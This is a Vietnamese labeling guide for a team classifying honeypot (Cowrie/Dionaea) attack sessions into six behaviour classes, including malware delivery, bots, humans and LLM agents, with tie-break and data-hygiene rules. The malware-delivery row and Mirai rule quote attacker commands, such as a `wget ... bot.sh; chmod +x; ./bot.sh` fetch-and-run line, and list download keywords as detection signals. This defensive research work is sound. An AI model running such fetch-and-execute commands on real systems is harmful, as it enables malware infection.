# Tài Liệu Hướng Dẫn Gán Nhãn 6 Lớp Hành Vi (T15 – Group G06)

> **Phạm vi áp dụng:** Thống nhất nhãn phiên (`session-level label`) giữa **A – Phong** (Cowrie/Feature/Policy), **B – Tài** (Dionaea, *Honey for the Agent*, EDA/Split) và **C – Khánh** (Sinh kịch bản trong VM `t15-lab`).  
> **Nguồn chuẩn trong code:** Import trực tiếp từ [`src/common/taxonomy.py`](../src/common/taxonomy.py) — tuyệt đối không tự gõ tay chuỗi tên lớp.

---

## 1. Bảng Định Nghĩa & Dấu Hiệu Nhận Biết 6 Lớp Hành Vi

| ID | Nhãn chuẩn (`label_name`) | Dấu hiệu trên **Cowrie** (SSH/Telnet JSON) | Dấu hiệu trên **Dionaea** / Nguồn khác | Ví dụ hành vi điển hình |
| :-: | :--- | :--- | :--- | :--- |
| **`0`** | `recon_scan` *(Dò quét nhẹ)* | Kết nối kiểm tra cổng/banner mà không thử mật khẩu (`login_attempts == 0`, `command_count == 0`) **hoặc** đăng nhập được nhưng chỉ chạy $\le 2$ lệnh kiểm tra đơn lẻ (`login_failed < 3`) rồi thoát. | Chỉ mở kết nối dò cổng dịch vụ (`connection`), không gửi payload hay brute-force SMB/MSSQL. | Quét banner SSH (`nmap`/`zgrab`), hoặc chạy `uname -a` / `echo ok` rồi ngắt kết nối. |
| **`1`** | `brute_force` *(Nhồi mật khẩu)* | Phiên chỉ thử mật khẩu thất bại mà không vào được shell (`login.failed >= 1`, `login.success == 0`, `0` lệnh — kiểu rải credential 1 lần/kết nối TCP) **hoặc** có $\ge 3$ sự kiện `cowrie.login.failed` trong cùng phiên và $\le 2$ lệnh. | Nhiều lần thử xác thực thất bại trên FTP / MSSQL / SMB mà không thả tệp. | Công cụ Go SSH scanner / Hydra / Patator thử `root/admin/123456`. |
| **`2`** | `malware_delivery` *(Tải & chạy mã độc)* | Có sự kiện `cowrie.session.file_download` / `file_upload` **hoặc** lệnh tải/thực thi payload: `wget`, `tftp`, `ftpget`, `busybox wget`, `chmod +x`, `curl` kèm `-o/-O` hoặc `| sh`. *(`curl ifconfig.me` thuần túy KHÔNG tính là mã độc.)* | Có sự kiện thu giữ mẫu/luồng tải (`dionaea.download.offer`, `dionaea.download.complete`, mã băm SHA-256/MD5). | `cd /tmp; wget http://.../bot.sh; chmod +x bot.sh; ./bot.sh` |
| **`3`** | `automated_bot` *(Bot tự động)* | Đăng nhập thành công, chạy $\ge 3$ lệnh hậu khai thác theo kịch bản cố định nhưng **không tải file ngoài**; khoảng nghỉ giữa các lệnh rất ngắn & đều ($\sigma_{\Delta t} \le 0.5\text{s}$), không gõ sai. | Chuỗi request khai thác tự động lặp lại cùng mẫu nhưng không phát sinh tải payload. | Script tự động đọc `/proc/cpuinfo`, xóa `.bash_history`, đổi khóa SSH hàng loạt. |
| **`4`** | `human_interactive` *(Người thật)* | Đăng nhập thành công, có lệnh khám phá tương tác (`ls`, `cd`, `pwd`, `cat`, `whoami`..., **không phải** chuỗi lệnh bot router `enable/system`, `/ip cloud`) kèm khoảng nghỉ biến thiên ($\sigma_{\Delta t} > 0.5\text{s}$) hoặc gõ sai ở nhịp chậm ($\bar{\Delta t} \ge 1.0\text{s}$). | Không áp dụng chính trên Dionaea (chủ yếu từ phiên gõ tay trong lab & Cowrie). | Người tấn công gõ `ls -la`, gõ nhầm `ca /etc/passwd`, sửa lại `cat /etc/passwd`. |
| **`5`** | `llm_agent` *(Tác nhân LLM)* | Nguồn đã xác thực từ dataset ***Honey for the Agent*** hoặc agent LLM trong lab: chuỗi lệnh thích ứng trực tiếp theo thông báo lỗi của lệnh liền trước, cú pháp chuẩn xác (hiếm lỗi chính tả kiểu người). *Nhãn này chỉ lấy từ nguồn đã xác thực; chưa có ngưỡng thời gian định lượng, cần xem dữ liệu thật rồi mới chốt.* | Dataset *Honey for the Agent* / trace tác nhân tự hành có metadata gốc là LLM. | Gặp lỗi thiếu `ip`, agent tự động đổi sang `ifconfig` hoặc đọc `/proc/net/arp` ngay bước kế tiếp. |

---

## 2. Quy Tắc Ưu Tiên Khi Phiên Có Nhiều Hành Vi (Tie-Breaking Rule)

Một phiên thực tế thường trải qua nhiều pha (ví dụ: *Brute-force 5 lần $\rightarrow$ Đăng nhập được $\rightarrow$ Bot tự động chạy `wget` tải mã độc*). Khi gán **1 nhãn duy nhất cho toàn phiên**, bắt buộc xét từ trên xuống dưới theo thứ tự ưu tiên `PRECEDENCE_ORDER = [5, 2, 4, 3, 1, 0]` (đã cài đặt trong `resolve_multi_labels()`):

1. **Bước 1 – Có nguồn xác thực là Tác nhân LLM?** $\rightarrow$ Gán **`5` (`llm_agent`)**.
2. **Bước 2 – Có hành vi tải/thả tệp hoặc lệnh tải/thực thi payload?** $\rightarrow$ Gán **`2` (`malware_delivery`)** *(kể cả trước đó có brute-force hay chạy bằng bot/người)*.
3. **Bước 3 – Có tương tác shell thủ công của người (nhịp gõ biến thiên, gõ sai, dò thư mục)?** $\rightarrow$ Gán **`4` (`human_interactive`)**.
4. **Bước 4 – Có chuỗi $\ge 3$ lệnh tự động tốc độ cao/đều đặn trong shell?** $\rightarrow$ Gán **`3` (`automated_bot`)**.
5. **Bước 5 – Phiên thử mật khẩu thất bại (`login.failed >= 1, login.success == 0, 0 lệnh` hoặc `login.failed >= 3, <= 2 lệnh`)?** $\rightarrow$ Gán **`1` (`brute_force`)**.
6. **Bước 6 – Các phiên kết nối ngắn / $\le 2$ lệnh thăm dò còn lại:** $\rightarrow$ Gán **`0` (`recon_scan`)**.

---

## 3. Ánh Xạ Kịch Bản Sinh Dữ Liệu Có Nhãn Trong Lab `t15-lab` (Dành cho C – Khánh)

Khi C chạy script sinh phiên tấn công trong mạng `host-only`, file manifest nhãn xuất ra phải gắn đúng mã chuẩn sau:
- Kịch bản `nmap -sV` / kết nối SSH lấy banner hoặc gõ `uname -a` rồi thoát $\rightarrow$ `0` (`recon_scan`)
- Kịch bản Hydra / Paramiko thử sai mật khẩu $\ge 3$ lần $\rightarrow$ `1` (`brute_force`)
- Kịch bản đăng nhập + chạy `wget` (hoặc `curl -O`) tải **file dummy vô hại** nội bộ lab + `chmod +x` $\rightarrow$ `2` (`malware_delivery`)
- Kịch bản Paramiko bắn liên tiếp chuỗi 5–10 lệnh dò hệ thống không nghỉ, không tải file $\rightarrow$ `3` (`automated_bot`)
- Kịch bản thành viên tự SSH vào gõ tay tìm kiếm file nhạy cảm giả (có dừng nghỉ, gõ nhầm tự nhiên) $\rightarrow$ `4` (`human_interactive`)

---

## 4. Quy Tắc Loại Trừ & Chống Rò Rỉ Dữ Liệu (Data Hygiene)
- **Loại bỏ phiên rỗng/hỏng:** Bỏ các dòng JSON bị cắt cụt (corrupted JSON) hoặc phiên không có `session` ID hợp lệ.
- **Ẩn danh & chống học vẹt nguồn:** Băm `src_ip` thành `src_ip_hash` ngay ở Parser (M1), URL/IPv4 trong lệnh bị che thành `<URL>`/`<IP>`; **cấm đưa `src_ip` / `src_ip_hash` vào ma trận đặc trưng (M2)**; chỉ dùng `src_ip_hash` để gom nhóm khi chia `train/val/test` (`src/m1_data_pipeline/splitter.py`) sao cho cùng một nguồn tấn công không bao giờ xuất hiện ở cả hai tập.
- **Cảnh báo nhãn vòng tròn:** Cột `rule_hint_label_id` do parser tự sinh bằng các luật ở trên, chỉ dùng để lọc/khám phá nhanh. **Không dùng làm nhãn huấn luyện/đánh giá** (đặc trưng dùng đúng các tín hiệu đó nên `macro-F1` sẽ ảo). Nhãn thật (`label_id`) lấy từ kịch bản lab của C và Honey for the Agent; nếu phải gán nhãn log public thì kiểm tay một mẫu nhỏ và ghi rõ trong báo cáo.
- **Salt băm IP:** để trong `T15_IP_SALT` hoặc file `.ip_salt` (đã git-ignore), không commit lên repo.

---

## 5. Quy Tắc Bổ Sung (chốt 2026-12-25): bot Mirai chỉ gọi `tftp`/`wget` trống

- **Phiên chỉ gọi `tftp` / `wget` / `busybox wget` không có URL, không có sự kiện `file_download`/`file_upload` (`file_transfer_count == 0`, không có hash tải về) là kiểm tra khả năng của bot, không phải tải mã độc** -> `3` (`automated_bot`), dù có từ khóa `wget`/`tftp`. Mẫu điển hình: `enable ; system ; shell ; sh ; cat /proc/mounts ; /bin/busybox XXXXX ; ... ; tftp; wget; ... ; rm .s; exit`.
- Chỉ khi có URL được gọi (`wget <URL>`, `curl -O <URL>`, `... | sh`) hoặc có sự kiện tải/thả tệp thì mới là `2` (`malware_delivery`).
- Phiên chèn khóa SSH (`mdrfckr`) có sự kiện tệp (`file_transfer_count >= 2`) vẫn xếp `2` theo quy tắc sự kiện tệp; đây là trường hợp mơ hồ, ghi `reviewer_note` trong `artifacts/metrics/external_kaggle/review_labels.csv`.
- Áp dụng cho 15 phiên Kaggle trong tập test độc lập (141 phiên, `artifacts/metrics/external_kaggle/`): gán `3`, khác `rule_hint_label_id` (`2`). Tập này **không dùng để huấn luyện**.
- Kịch bản lab `mirai_bot` sinh 2 họ Mirai theo quy tắc trên, nhãn `automated_bot`.
